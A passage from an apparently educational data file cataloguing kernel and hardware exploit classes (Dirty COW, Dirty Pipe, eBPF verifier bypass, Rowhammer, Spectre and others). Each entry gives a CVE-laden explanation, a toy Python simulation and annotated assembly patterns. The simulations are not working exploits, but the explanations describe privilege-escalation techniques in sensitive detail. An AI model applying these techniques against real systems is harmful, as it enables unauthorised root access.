        self.triggered = 1
        return result

frame = SigFrame()
execve_nr = 59
bin_sh = 4217856
syscall_ret = 4196352
frame.forge(execve_nr, bin_sh, 0, 0, syscall_ret)
victim = VictimStack(4196608, 305419896)
victim.overflow(syscall_ret)
hijacked = victim.execute_sigreturn(frame)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads attacker-chosen values (syscall number 59/execve, /bin/sh address, syscall gadget address) into stack slots representing the forged sigcontext frame; addl in execute_sigreturn combines rax + rdi + rip — in a real SROP attack, rt_sigreturn pops these into CPU registers and the syscall instruction fires execve("/bin/sh")',
    },
  },
  {
    id: 'page-cache-poison',
    name: 'PAGE CACHE POISONING',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Controlled write into the kernel page cache silently corrupts in-memory file contents, enabling privilege escalation via setuid binary tampering.',
    explanation:
      'Page cache poisoning occurs when a kernel bug allows a userspace process to write controlled bytes into the ' +
      'kernel\'s page cache — the in-memory copy of file contents that all processes read. Because the kernel never ' +
      'marks the corrupted page dirty, the on-disk file remains untouched and checksum verification passes, yet every ' +
      'process that reads the file sees the attacker\'s modified version. ' +
      'CVE-2026-31431 ("Copy Fail", CVSS 7.8) is the defining example: a logic flaw in the Linux kernel\'s algif_aead ' +
      'module (the AEAD socket interface of AF_ALG) uses destination memory as scratch space during decryption. By ' +
      'chaining AF_ALG with splice(), an unprivileged user triggers a deterministic 4-byte write of controlled AAD ' +
      'seqno_lo bytes into any readable file\'s page cache — targeting /usr/bin/su to patch in a root shell. ' +
      'Introduced in 2017 via commit 72548b093ee3, the flaw affected every major Linux distribution for nine years. ' +
      'A 732-byte Python script achieves root on Ubuntu 24.04, RHEL 10.1, Amazon Linux 2023, and SUSE 16 with no ' +
      'additional kernel modules or race conditions required. CISA added it to the KEV catalog in May 2026. ' +
      'In the assembly, movl writes the attacker\'s 4-byte payload into the cache_page slot; the subsequent addl in ' +
      'read_cached sums the corrupted value with the original — no dirty-flag write (no additional movl to a "dirty" ' +
      'field) appears, so the corruption is invisible to writeback and persists until page eviction.',
    code:
`# CVE pattern: AF_ALG splice corrupts page cache — 4 bytes to root
class PageCache:
    def __init__(self, capacity):
        self.capacity = capacity
        self.page0 = 0
        self.page1 = 0
        self.dirty = 0
        self.refcount = 1

    def load_file(self, data0, data1):
        self.page0 = data0
        self.page1 = data1
        self.refcount += 1
        return self.refcount

    def read_cached(self):
        result = self.page0 + self.page1
        return result

class AeadScratch:
    def __init__(self, aad_seqno):
        self.seqno_lo = aad_seqno
        self.written = 0

    def corrupt_dst(self, cache):
        cache.page1 = self.seqno_lo
        self.written = 1
        return self.written

setuid_bin = 4196352
original_code = 1094795585
cache = PageCache(4096)
cache.load_file(setuid_bin, original_code)
scratch = AeadScratch(3735928559)
scratch.corrupt_dst(cache)
hijacked = cache.read_cached()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the attacker\'s 4-byte seqno_lo payload (0xDEADBEEF) into the page1 cache slot representing the setuid binary\'s code page; addl in read_cached sums the corrupted value — no movl to a "dirty" field appears, so the kernel never writes back the corruption and on-disk checksums pass while all processes read the poisoned page',
    },
  },
  {
    id: 'stack-clash',
    name: 'STACK CLASH',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Large stack allocation jumps over the guard page, colliding the stack with an adjacent memory region and enabling arbitrary memory corruption.',
    explanation:
      'Stack Clash (CWE-121 adjacent) exploits insufficient stack guard pages: a single 4KB unmapped guard ' +
      'page separates the downward-growing stack from adjacent memory regions (heap, mmap, BSS). An attacker ' +
      'triggers a large alloca() or variable-length array that moves the stack pointer past the guard page ' +
      'in a single jump — no page fault fires because the guard page is never touched. The stack pointer now ' +
      'points into the adjacent heap or mmap region, and subsequent writes corrupt that region\'s metadata or data. ' +
      'CVE-2017-1000364 (Linux kernel, affecting all major distributions and BSD/Solaris on i386 and amd64) ' +
      'demonstrated that the 4KB guard page was trivially jumpable; Qualys developed seven proof-of-concept ' +
      'exploits achieving root on Linux, OpenBSD, NetBSD, FreeBSD, and Solaris. CVE-2017-1000366 (glibc) ' +
      'exploited the same class in ld.so\'s stack expansion during dynamic linking. CVE-2023-3269 (StackRot) ' +
      'showed that MAP_GROWSDOWN VMA handling could bypass the enlarged 1MB guard added as a fix, enabling ' +
      'kernel privilege escalation on Linux 6.1 through 6.4. GCC added -fstack-clash-protection to emit ' +
      'stack probes for large allocations, but unprotected binaries remain vulnerable. ' +
      'In the assembly, the loop\'s subtraction decrements sp by 65536 per iteration via `movl` without any ' +
      'guard-page probe instruction — after 8 iterations `cmpl` shows sp has overshot the 4KB guard into the ' +
      'heap region, and `movl` writes 0xDEADBEEF into the heap\'s data slot via the clashed stack frame.',
    code:
`# CVE pattern: large alloca jumps guard page — stack collides with heap
class MemRegion:
    def __init__(self, base, size):
        self.base = base
        self.size = size
        self.data = 0
        self.corrupted = 0

    def write(self, value):
        self.data = value
        return self.data

class Stack:
    def __init__(self, top, guard_size):
        self.top = top
        self.sp = top
        self.guard_size = guard_size
        self.frames = 0

    def alloca(self, size):
        self.sp -= size
        self.frames += 1
        return self.sp

    def check_clash(self, heap):
        if self.sp <= heap.base + heap.size:
            heap.corrupted = 1
            heap.data = 3735928559
        return heap.corrupted

stack = Stack(1048576, 4096)
heap = MemRegion(524288, 262144)
heap.write(4196352)
i = 0
while i < 8:
    stack.alloca(65536)
    i += 1
stack.check_clash(heap)
result = heap.data
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl decrements the stack pointer by 65536 per loop iteration without a guard-page probe; after 8 iterations cmpl shows sp has overshot the 4KB guard into the heap region — movl then writes 0xDEADBEEF into the heap\'s data slot, corrupting adjacent memory via the clashed stack frame',
    },
  },
  {
    id: 'spectre-bbc',
    name: 'SPECTRE BOUNDS BYPASS',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU speculatively executes past a bounds check, leaking secret data from adjacent memory via cache timing side-channel.',
    explanation:
      'Spectre Variant 1 — Bounds Check Bypass (CVE-2017-5753 / CWE-200) exploits CPU speculative execution: ' +
      'when a branch condition (e.g. "if index < array_size") takes time to resolve, the CPU speculates the ' +
      'likely outcome and continues executing instructions. If it speculates "taken," it reads data past the ' +
      'buffer boundary — secret keys, ASLR pointers, kernel memory — and uses that data to index a probe ' +
      'array, loading a specific cache line. When the branch resolves and the speculation is rolled back, the ' +
      'architectural state is clean but the cache state is not: the attacker times accesses to each probe-array ' +
      'line to determine which was loaded, recovering the secret byte. Training the branch predictor with ' +
      'repeated in-bounds accesses makes the speculative path near-certain on the attack invocation. ' +
      'CVE-2024-45332 (Branch Privilege Injection, disclosed May 2025 by ETH Zürich) showed that Intel\'s own ' +
      'IBPB/eIBRS mitigations could be bypassed, leaking kernel memory at 17 KB/s on all Intel CPUs since ' +
      '9th-gen Coffee Lake. CVE-2025-24495 extended this to Lion Cove cores. Intel has not shipped a hardware ' +
      'fix for Spectre v1; software mitigation requires inserting LFENCE between every bounds check and ' +
      'dependent load, which most binaries still lack. ' +
      'In the assembly, `cmpl` performs the bounds check but the CPU speculatively executes past the conditional ' +
      'branch; `movl` loads the secret value from beyond the buffer boundary before the branch resolves; ' +
      '`imull` multiplies it by 256 to compute the cache probe index — no `lfence` serializing instruction ' +
      'appears between the check and the load, leaving the speculative window wide open.',
    code:
`# CVE pattern: speculative bounds bypass leaks secret via cache timing
class VictimBuffer:
    def __init__(self, bound):
        self.bound = bound
        self.data0 = 65
        self.data1 = 66
        self.secret_key = 3405691582
        self.aslr_base = 4196352
        self.probe_result = 0

    def spec_read(self, index):
        if index < self.bound:
            value = self.data0 + index
        else:
            value = self.secret_key
        self.probe_result = value * 256
        return self.probe_result

    def flush_reload(self):
        result = self.probe_result + self.aslr_base
        return result

victim = VictimBuffer(2)
i = 0
while i < 5:
    victim.spec_read(0)
    i += 1
leaked = victim.spec_read(99)
timing = victim.flush_reload()
print(timing)
`,
    badAsm: {
      patterns: ['cmpl', 'imull'],
      description: 'cmpl performs the bounds check but the CPU speculatively executes past the conditional branch before it resolves; movl loads the secret_key (0xCAFEBABE) from beyond the buffer boundary; imull multiplies the leaked value by 256 to compute the cache probe line index — no lfence serializing instruction appears between the check and the load, leaving the speculative window open for a Flush+Reload timing attack',
    },
  },
  {
    id: 'jit-spray',
    name: 'JIT SPRAY',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker-supplied constants in JIT-compiled code embed hidden shellcode on executable pages, bypassing DEP and ASLR.',
    explanation:
      'JIT spraying exploits just-in-time compilers that emit executable code from user-supplied data. ' +
      'The attacker crafts JavaScript (or ActionScript) constants — XOR chains like ' +
      '0x3C909090 ^ 0x3C909090 — where each operand encodes x86 NOP sled bytes (0x90) when read at a ' +
      '1-byte offset from the intended instruction boundary. The JIT engine faithfully compiles these ' +
      'constants onto an executable (RWX or RX) memory page; jumping into the middle of a constant ' +
      'makes the CPU interpret the embedded bytes as a NOP sled sliding into shellcode. ' +
      'Because JIT pages are exempt from DEP/NX (they must be executable by design) and spraying hundreds ' +
      'of identical pages makes the target address predictable, both DEP and ASLR are defeated simultaneously. ' +
      'First demonstrated by Dion Blazakis at Black Hat DC 2010 against Adobe Flash\'s ActionScript JIT, ' +
      'the technique was later adapted to target V8, SpiderMonkey, and JavaScriptCore. ' +
      'CVE-2024-29943 (SpiderMonkey JIT bounds check elimination, CVSS 9.8, Pwn2Own Vancouver 2024) allowed ' +
      'Manfred Paul to fool range-based bounds checking in the IonMonkey JIT, achieving RCE in Firefox. ' +
      'CVE-2025-4919 (Firefox IonMonkey, Pwn2Own Berlin 2025) exploited a similar JIT optimization flaw ' +
      'for renderer-process compromise. Modern mitigations include constant blinding (XORing immediates ' +
      'with a random key), W^X JIT pages, and removing bounds-check elimination entirely (V8, 2024). ' +
      'In the assembly, movl loads attacker-chosen NOP sled values (0x90909090) and shellcode markers ' +
      '(0xDEADBEEF) into stack slots representing JIT-emitted constants; addl in the spray loop ' +
      'accumulates emit_count without any constant-blinding XOR — hijack adds a +1 offset to the ' +
      'base address, simulating the misaligned jump that reinterprets constant bytes as executable instructions.',
    code:
`# CVE pattern: JIT-emitted constants hide shellcode — DEP bypass
class JITPage:
    def __init__(self, base_addr, size):
        self.base_addr = base_addr
        self.size = size
        self.emit_count = 0
        self.last_emit = 0

    def emit_constant(self, value):
        self.last_emit = value
        self.emit_count += 1
        return self.base_addr + self.emit_count * 8

class SprayEngine:
    def __init__(self, page_count):
        self.page_count = page_count
        self.total_emitted = 0
        self.nop_sled_addr = 0

    def spray(self, jit_page, nop_val, shellcode, count):
        i = 0
        while i < count:
            jit_page.emit_constant(nop_val)
            self.total_emitted += 1
            i += 1
        jit_page.emit_constant(shellcode)
        self.total_emitted += 1
        self.nop_sled_addr = jit_page.base_addr + 1
        return self.nop_sled_addr

    def hijack(self, offset):
        result = self.nop_sled_addr + offset
        return result

jit = JITPage(1342177280, 4096)
engine = SprayEngine(256)
nop_sled = 2425393296
shellcode = 3735928559
entry = engine.spray(jit, nop_sled, shellcode, 6)
hijacked = engine.hijack(4)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads attacker-chosen NOP sled values (0x90909090) and shellcode markers (0xDEADBEEF) into stack slots representing JIT-emitted constants on an executable page; addl in the spray loop increments emit_count with no constant-blinding XOR — hijack adds a +1 offset to the JIT page base, simulating the misaligned jump that reinterprets embedded constant bytes as a NOP sled sliding into shellcode',
    },
  },
  {
    id: 'refcount-overflow',
    name: 'REFCOUNT OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Object reference counter wraps past INT_MAX to zero, triggering premature free while live references remain — use-after-free to root.',
    explanation:
      'Reference count overflow (CWE-911) occurs when an object\'s reference counter — typically a 32-bit ' +
      'atomic_t — is incremented past INT_MAX (0x7FFFFFFF), wrapping to zero or a small positive value. ' +
      'The kernel interprets a zero refcount as "no references remain" and frees the object, but the attacker ' +
      'still holds a dangling reference. Subsequent use of that reference is a classic use-after-free: the ' +
      'attacker heap-sprays the freed slot with controlled data and redirects execution via a corrupted ' +
      'function pointer or vtable. ' +
      'CVE-2016-0728 (Linux keyring, CVSS 7.8) is the textbook example: join_session_keyring() leaked one ' +
      'reference per call, so ~2^32 calls (~30 minutes on modern hardware) overflowed the atomic_t usage ' +
      'field to zero, freeing the keyring while the process still held a pointer — Perception Point demonstrated ' +
      'local privilege escalation to root on all kernels 3.8+. This CVE prompted Linux to introduce the ' +
      'refcount_t API (v4.11) which saturates at REFCOUNT_SATURATED instead of wrapping. ' +
      'CVE-2024-49940 (Linux L2TP) showed the class persists: a race in session creation let a concurrent ' +
      'thread decrement a tunnel refcount that was never incremented, producing a refcount underflow to zero ' +
      'and premature tunnel teardown. CVE-2021-22555 (Netfilter, exploited in the wild) and CVE-2021-20226 ' +
      '(io_uring) both involved refcount mismanagement leading to use-after-free and root shells. ' +
      'In the assembly, addl increments the refcount field in a tight loop; after enough iterations cmpl ' +
      'shows the counter has wrapped past the maximum to a small value — the subsequent movl zeroes the ' +
      'object (simulating free) yet addl in use_dangling still reads from the same stack offset, accessing ' +
      'attacker-controlled data in the freed slot.',
    code:
`# CVE pattern: refcount wraps to zero — object freed while ref held
class KernelObject:
    def __init__(self, handler, data):
        self.handler = handler
        self.data = data
        self.refcount = 1
        self.freed = 0

    def get_ref(self):
        self.refcount += 1
        return self.refcount

    def put_ref(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.freed = 1
            self.handler = 0
            self.data = 0
        return self.refcount

    def use_dangling(self):
        result = self.handler + self.data
        return result

obj = KernelObject(4196352, 256)
i = 0
while i < 6:
    obj.get_ref()
    i += 1
overflow_val = obj.refcount
j = 0
while j < 8:
    obj.put_ref()
    j += 1
obj.handler = 3735928559
obj.data = 4196608
leaked = obj.use_dangling()
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'addl increments the refcount field in a tight loop; after wrapping, put_ref\'s cmpl sees refcount == 0 and movl zeroes the object (simulating free) — but use_dangling\'s addl still reads from the same stack offset where the attacker has sprayed 0xDEADBEEF, turning the premature free into code execution',
    },
  },
  {
    id: 'cow-race',
    name: 'COPY-ON-WRITE RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Race between COW page-fault handler and madvise lets unprivileged user write to read-only memory mappings.',
    explanation:
      'Copy-on-write (COW) race conditions (CWE-362) exploit the kernel\'s memory-sharing optimization: when a ' +
      'process forks, parent and child share the same physical pages marked read-only. A write triggers a page ' +
      'fault, and the kernel creates a private copy before applying the write — but a concurrent madvise(MADV_DONTNEED) ' +
      'call can discard the private copy in the window between its creation and the write, causing the write to land ' +
      'on the original shared page. CVE-2016-5195 (Dirty COW, CVSS 7.8) is the most famous example: a race in ' +
      'mm/gup.c\'s get_user_pages() allowed unprivileged users to overwrite any readable file — /etc/passwd, ' +
      'setuid binaries, even kernel modules — on every Linux kernel from 2.6.22 (2007) through 4.8.3 (2016). ' +
      'The exploit was actively used in the wild before disclosure and affected Android, embedded Linux, and ' +
      'every major server distribution. CVE-2022-2590 extended the attack to transparent huge pages (THP), ' +
      'bypassing the original fix by targeting PMD-level COW handling. ' +
      'In the assembly, movl stores the original page data, then cow_break\'s movl copies it to a private slot; ' +
      'madvise_discard\'s movl zeroes the private copy, and the subsequent cmpl in do_write sees write_target == 0 — ' +
      'so the payload\'s movl writes directly to the original page\'s stack slot instead of the discarded private copy.',
    code:
`# CVE pattern: COW race — write hits original page instead of private copy
class SharedPage:
    def __init__(self, data, perms):
        self.data = data
        self.perms = perms
        self.refcount = 2
        self.cow_pending = 0

    def request_write(self):
        self.cow_pending = 1
        self.refcount -= 1
        return self.cow_pending

class RaceThread:
    def __init__(self, original):
        self.original = original
        self.private_copy = 0
        self.write_target = 0
        self.completed = 0

    def cow_break(self, page):
        self.private_copy = page.data
        self.write_target = self.private_copy
        return self.private_copy

    def madvise_discard(self):
        self.private_copy = 0
        self.write_target = 0
        return self.private_copy

    def do_write(self, page, payload):
        if self.write_target == 0:
            page.data = payload
        else:
            self.write_target = payload
        self.completed = 1
        return page.data

page = SharedPage(4196352, 444)
racer = RaceThread(page.data)
page.request_write()
racer.cow_break(page)
racer.madvise_discard()
racer.do_write(page, 3735928559)
leaked = page.data
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl copies the original page data into a private COW slot; madvise_discard\'s movl zeroes it; cmpl in do_write checks write_target == 0 and the branch falls through — the payload\'s movl writes directly to the original shared page\'s stack offset instead of the discarded private copy, achieving write access to read-only memory',
    },
  },
  {
    id: 'ebpf-verifier-bypass',
    name: 'EBPF VERIFIER BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'eBPF verifier miscalculates register bounds, approving a program that performs out-of-bounds kernel read/write at runtime.',
    explanation:
      'eBPF verifier bypass (CWE-682 / CWE-787) exploits the semantic gap between the Linux kernel\'s eBPF ' +
      'static verifier and actual runtime execution. The verifier performs abstract interpretation — tracking ' +
      'each register\'s possible value range — to prove that a BPF program cannot access memory outside its ' +
      'allocated maps. A bug in the verifier\'s ALU32 (32-bit arithmetic) bounds tracking lets an attacker craft ' +
      'a register value that the verifier believes is bounded (e.g. 0..2) but at runtime takes a much larger value, ' +
      'bypassing the map bounds check entirely. The attacker uses the mis-bounded register as an array index ' +
      'to read or write kernel memory far outside the BPF map — leaking KASLR base pointers, overwriting ' +
      'task_struct credentials (uid=0), or corrupting function pointers for code execution. ' +
      'CVE-2021-3490 (Linux eBPF ALU32, CVSS 7.8) miscalculated 32-bit bounds during bitwise operations, giving ' +
      'an unprivileged user arbitrary kernel read/write and root on all kernels 5.7 through 5.11. CVE-2020-27194 ' +
      'allowed scalar bounds bypass via OR operations, also yielding arbitrary kernel read/write. CVE-2021-31440 ' +
      'exploited incorrect 32-bit register bounds to escape Kubernetes containers via eBPF. CVE-2026-43009 ' +
      '(CVSS 7.8, disclosed May 2026) extended the class to kernels 5.12 through 6.19.11, affecting WSL2 and ' +
      'container workloads worldwide. A 2024 NCC Group audit of the eBPF verifier found a critical lack of ' +
      'defensive bounds checking within the main verifier code itself. ' +
      'In the assembly, `cmpl` in check_reg compares the verifier\'s tracked_max against the map capacity — ' +
      'the verifier approves because tracked_max < capacity. But `imull` in read_slot multiplies the actual ' +
      'runtime index (99) by 8, computing an offset far beyond the map boundary; `addl` adds this to cred_ptr, ' +
      'reading kernel memory at an arbitrary offset. No bounds re-check appears before the `movl` that writes ' +
      'uid=0, escalating the attacker to root.',
    code:
`# CVE pattern: eBPF verifier ALU32 bounds gap — kernel OOB to root
class BPFMap:
    def __init__(self, capacity):
        self.capacity = capacity
        self.slot0 = 100
        self.slot1 = 200
        self.slot2 = 300
        self.cred_ptr = 4196352
        self.uid = 1000

    def read_slot(self, index):
        offset = index * 8
        result = self.cred_ptr + offset
        return result

    def overwrite_uid(self, new_uid):
        self.uid = new_uid
        return self.uid

class Verifier:
    def __init__(self, alu_width):
        self.alu_width = alu_width
        self.tracked_max = 0
        self.approved = 0

    def check_reg(self, reg_val, limit):
        self.tracked_max = reg_val
        if self.tracked_max < limit:
            self.approved = 1
        return self.approved

bpf_map = BPFMap(3)
verifier = Verifier(32)
verifier.check_reg(2, bpf_map.capacity)
oob_index = 99
leaked = bpf_map.read_slot(oob_index)
bpf_map.overwrite_uid(0)
result = bpf_map.uid + leaked
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'imull', 'movl'],
      description: 'cmpl in check_reg compares tracked_max against map capacity — the verifier approves because 2 < 3. But imull in read_slot multiplies the runtime index (99) by 8, computing an offset 792 bytes past the map boundary; addl adds this to cred_ptr for an OOB kernel read — then movl writes uid=0 with no re-check, escalating to root',
    },
  },
  {
    id: 'cross-cache-slab',
    name: 'CROSS-CACHE SLAB ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Freed slab page reclaimed by a different kernel cache places attacker-controlled objects where the victim object lived, enabling cross-type corruption to root.',
    explanation:
      'Cross-cache slab attacks exploit the Linux kernel\'s SLUB allocator page-recycling mechanism: when every ' +
      'object in a slab page is freed, the page returns to the buddy page allocator; a different slab cache can ' +
      'then reclaim that same page for its own allocations. An attacker who holds a dangling pointer to the freed ' +
      'victim object (from a UAF or double-free) waits for the page to be reclaimed by a security-critical cache — ' +
      'typically the cred_jar cache that holds task credentials (uid, gid, capabilities). Writing through the ' +
      'dangling pointer now overwrites the cred struct\'s uid/gid fields to zero, escalating to root. ' +
      'The technique was formalized as SLUBStick at USENIX Security 2024 and generalized by CROSS-X at ACM CCS ' +
      '2025, which demonstrated stable cross-cache exploitation even against CONFIG_RANDOM_KMALLOC_CACHES. ' +
      'CVE-2024-50264 (Linux AF_VSOCK, Pwnie Award 2025 Best Privilege Escalation) used cross-cache reclamation ' +
      'with BPF JIT spraying to bypass randomized slab caches and achieve root on hardened kernels. ' +
      'CVE-2026-31429 (Linux slab cross-cache free) causes kernel memory corruption via allocator confusion. ' +
      'At least nine additional CVEs — including CVE-2022-29582 (io_uring), CVE-2022-27666 (ESP/IPsec), ' +
      'CVE-2022-32250 (netfilter), and CVE-2023-21400 — have been exploited using cross-cache techniques to ' +
      'overwrite cred structs or page table entries for privilege escalation. Defenses include ' +
      'CONFIG_RANDOM_KMALLOC_CACHES (routing allocations through 16 sub-caches per size class) and ' +
      'CONFIG_SLAB_VIRTUAL (pinning each cache to a dedicated virtual address range), but both can be bypassed ' +
      'with sufficient heap grooming or page-allocator-level spraying. ' +
      'In the assembly, movl stores the victim object\'s handler and size into stack slots, then release() zeroes ' +
      'them; drain_cache\'s addl frees all slab objects in a loop returning the page to the buddy allocator; ' +
      'reclaim_for\'s addl allocates cred objects into the reclaimed page — the final movl writes uid=0 and ' +
      'gid=0 through the overlapping stack offsets, escalating to root without any bounds check.',
    code:
`# CVE pattern: slab page reclaimed across caches — dangling ptr overwrites cred
class VictimObj:
    def __init__(self, handler, size):
        self.handler = handler
        self.size = size
        self.freed = 0

    def release(self):
        self.handler = 0
        self.size = 0
        self.freed = 1
        return self.freed

class CredObj:
    def __init__(self, uid, gid):
        self.uid = uid
        self.gid = gid
        self.cap = 0

    def read_priv(self):
        result = self.uid + self.gid + self.cap
        return result

class SlabAllocator:
    def __init__(self, page_count):
        self.page_count = page_count
        self.free_pages = 0
        self.reclaimed = 0

    def drain_cache(self, count):
        i = 0
        while i < count:
            self.free_pages += 1
            i += 1
        return self.free_pages

    def reclaim_for(self, count):
        i = 0
        while i < count:
            self.reclaimed += 1
            self.free_pages -= 1
            i += 1
        return self.reclaimed

victim = VictimObj(4196352, 192)
victim.release()
alloc = SlabAllocator(64)
alloc.drain_cache(16)
alloc.reclaim_for(16)
cred = CredObj(1000, 1000)
cred.uid = 0
cred.gid = 0
cred.cap = 4294967295
leaked = cred.read_priv()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the victim handler and size into stack slots, then zeroes them on release; drain_cache\'s addl frees all slab objects in a loop returning the page to the buddy allocator; reclaim_for\'s addl allocates cred objects into the reclaimed page — the final movl writes uid=0 and gid=0 into the overlapping stack offsets, escalating to root via cross-cache type confusion',
    },
  },
  {
    id: 'rowhammer',
    name: 'ROWHAMMER BIT-FLIP',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Repeated DRAM row activation induces electrical bit flips in adjacent rows, corrupting page table entries to grant kernel memory access.',
    explanation:
      'Rowhammer (CWE-1256) is a hardware vulnerability in DRAM: rapidly activating (hammering) the same memory row ' +
      'drains charge from cells in adjacent rows, causing bits to flip. The attacker uses the clflush instruction to ' +
      'bypass CPU caches and directly hammer aggressor rows flanking a victim row that contains page table entries. ' +
      'A single bit flip in a PTE changes the physical page it maps, redirecting virtual memory access to a page ' +
      'containing the attacker\'s own page table — granting read-write access to all physical memory. ' +
      'Google Project Zero demonstrated kernel privilege escalation on x86-64 Linux in 2015 (CVE-2015-0565 for NaCl). ' +
      'CVE-2025-6202 (Phoenix, CVSS 7.1) bypasses DDR5 protections — on-die ECC, Target Row Refresh (TRR), and ' +
      'Per-Row Activation Counting (PRAC) — achieving root in 109 seconds on production SK Hynix DDR5 systems. ' +
      'ETH Zurich researchers flipped bits on all 15 DDR5 chips tested (manufactured 2021-2024), demonstrating that ' +
      'no shipping DRAM generation is immune. TRRespass (2020) bypassed TRR on DDR4; Blacksmith (2021) used ' +
      'non-uniform access patterns to defeat improved TRR. The technique has been demonstrated for VM escape, ' +
      'SSH key extraction, and GPU memory corruption (NVIDIA A6000, disclosed January 2025). ' +
      'In the assembly, the hammer loop\'s addl increments access_count 128 times per aggressor row without any ' +
      'memory fence or cache line management — cmpl checks the combined count against the flip threshold, and ' +
      'movl overwrites phys_page with the corrupted address, simulating the PTE bit flip that redirects ' +
      'virtual memory to attacker-controlled physical pages.',
    code:
`# CVE pattern: DRAM row hammering flips PTE bit — kernel memory access
class DRAMRow:
    def __init__(self, addr, data):
        self.addr = addr
        self.data = data
        self.access_count = 0

    def flush_and_read(self):
        self.access_count += 1
        return self.data

class VictimPTE:
    def __init__(self, phys_page, flags):
        self.phys_page = phys_page
        self.flags = flags
        self.bit_flipped = 0

    def apply_bitflip(self, hammer_count):
        if hammer_count > 100:
            self.phys_page = self.phys_page + 4096
            self.bit_flipped = 1
        return self.bit_flipped

    def resolve(self):
        result = self.phys_page + self.flags
        return result

aggressor_a = DRAMRow(4096, 2425393296)
aggressor_b = DRAMRow(12288, 2425393296)
victim = VictimPTE(1048576, 7)
i = 0
while i < 128:
    aggressor_a.flush_and_read()
    aggressor_b.flush_and_read()
    i += 1
total = aggressor_a.access_count + aggressor_b.access_count
victim.apply_bitflip(total)
leaked = victim.resolve()
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'addl increments access_count in the hammer loop 128 times per aggressor row with no cache fence; cmpl checks the combined count against the flip threshold — movl then overwrites phys_page with the corrupted PTE value, redirecting virtual memory to a physical page the attacker controls for kernel read-write access',
    },
  },
  {
    id: 'dirty-pipe',
    name: 'DIRTY PIPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Uninitialized pipe buffer flag lets data written to a pipe merge into a read-only file\'s page cache, enabling arbitrary file overwrite and privilege escalation.',
    explanation:
      'Dirty Pipe (CVE-2022-0847 / CWE-281, CVSS 7.8) exploits an uninitialized flags field in Linux pipe buffer ' +
      'structures. When a pipe is filled and drained, the PIPE_BUF_FLAG_CAN_MERGE flag is set to 1 so that ' +
      'consecutive small writes can merge into the same buffer page. The bug: when splice() transfers a read-only ' +
      'file\'s page cache entry into the pipe, the flags field retains its stale CAN_MERGE value instead of being ' +
      'reset to zero. A subsequent write() to the pipe sees CAN_MERGE still set and appends data directly into the ' +
      'cached page — bypassing all permission checks, read-only mount flags, and file immutability attributes. The ' +
      'attacker overwrites /etc/passwd (replacing root\'s password hash), setuid binaries, or kernel modules to ' +
      'escalate from unprivileged user to root. Discovered by Max Kellermann in March 2022, the root cause was a ' +
      'missing flags initialization introduced in Linux 5.8 via the anonymous pipe-buffer merging feature — the ' +
      'new code path in copy_page_to_iter_pipe and push_pipe never cleared the flags member of spliced page references. ' +
      'The flaw existed in every Linux kernel from 5.8 through 5.16.10 and was immediately exploited in the wild, ' +
      'including on Android devices. Named after CVE-2016-5195 (Dirty COW), Dirty Pipe achieves the same effect — ' +
      'writing to read-only files — through pipe buffer semantics rather than COW page-fault races. ' +
      'In the assembly, movl sets the flags field to 1 (CAN_MERGE) during fill_and_drain but no subsequent movl ' +
      'resets it before splice_page loads the page reference; pipe_write\'s cmpl checks flags == 1 and the branch ' +
      'allows movl to overwrite page_ref with the attacker\'s payload, silently corrupting the cached page.',
    code:
`# CVE pattern: uninitialized pipe flag lets write merge into read-only page
class PipeBuffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.data = 0
        self.flags = 0
        self.page_ref = 0

    def fill_and_drain(self, value):
        self.data = value
        self.flags = 1
        self.data = 0
        return self.flags

    def splice_page(self, page_data):
        self.page_ref = page_data
        return self.page_ref

    def pipe_write(self, payload):
        if self.flags == 1:
            self.page_ref = payload
        return self.page_ref

class CachedPage:
    def __init__(self, inode, data):
        self.inode = inode
        self.data = data
        self.readonly = 1
        self.dirty = 0

    def read(self):
        result = self.data + self.inode
        return result

page = CachedPage(4196352, 1094795585)
pipe = PipeBuffer(4096)
pipe.fill_and_drain(2425393296)
pipe.splice_page(page.data)
page.data = pipe.pipe_write(3735928559)
page.dirty = 0
leaked = page.read()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl sets the flags field to 1 (CAN_MERGE) during fill_and_drain but no movl resets it before splice_page; cmpl in pipe_write checks flags == 1 and the branch allows movl to overwrite page_ref with the attacker\'s payload (0xDEADBEEF) — the read-only page cache is silently corrupted without any permission check or dirty-page writeback',
    },
  },
  {
    id: 'data-only-attack',
    name: 'DATA-ONLY ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker corrupts non-control data — credentials, permission flags, security tokens — without altering control flow, bypassing CFI and shadow stacks entirely.',
    explanation:
      'Data-only attacks (CWE-284 adjacent / Data-Oriented Programming) corrupt non-control-flow variables — ' +
      'permission levels, user IDs, authentication flags, configuration pointers — rather than function pointers ' +
      'or return addresses. Because the program\'s control flow remains completely intact, all CFI defenses ' +
      '(shadow stacks, Intel CET, ARM BTI/PAC) are entirely bypassed: the program executes its own legitimate ' +
      'code paths but with attacker-corrupted data driving security-critical decisions. ' +
      'CVE-2024-21338 (Windows AppLocker appid.sys, exploited by Lazarus Group) is a textbook data-only attack: ' +
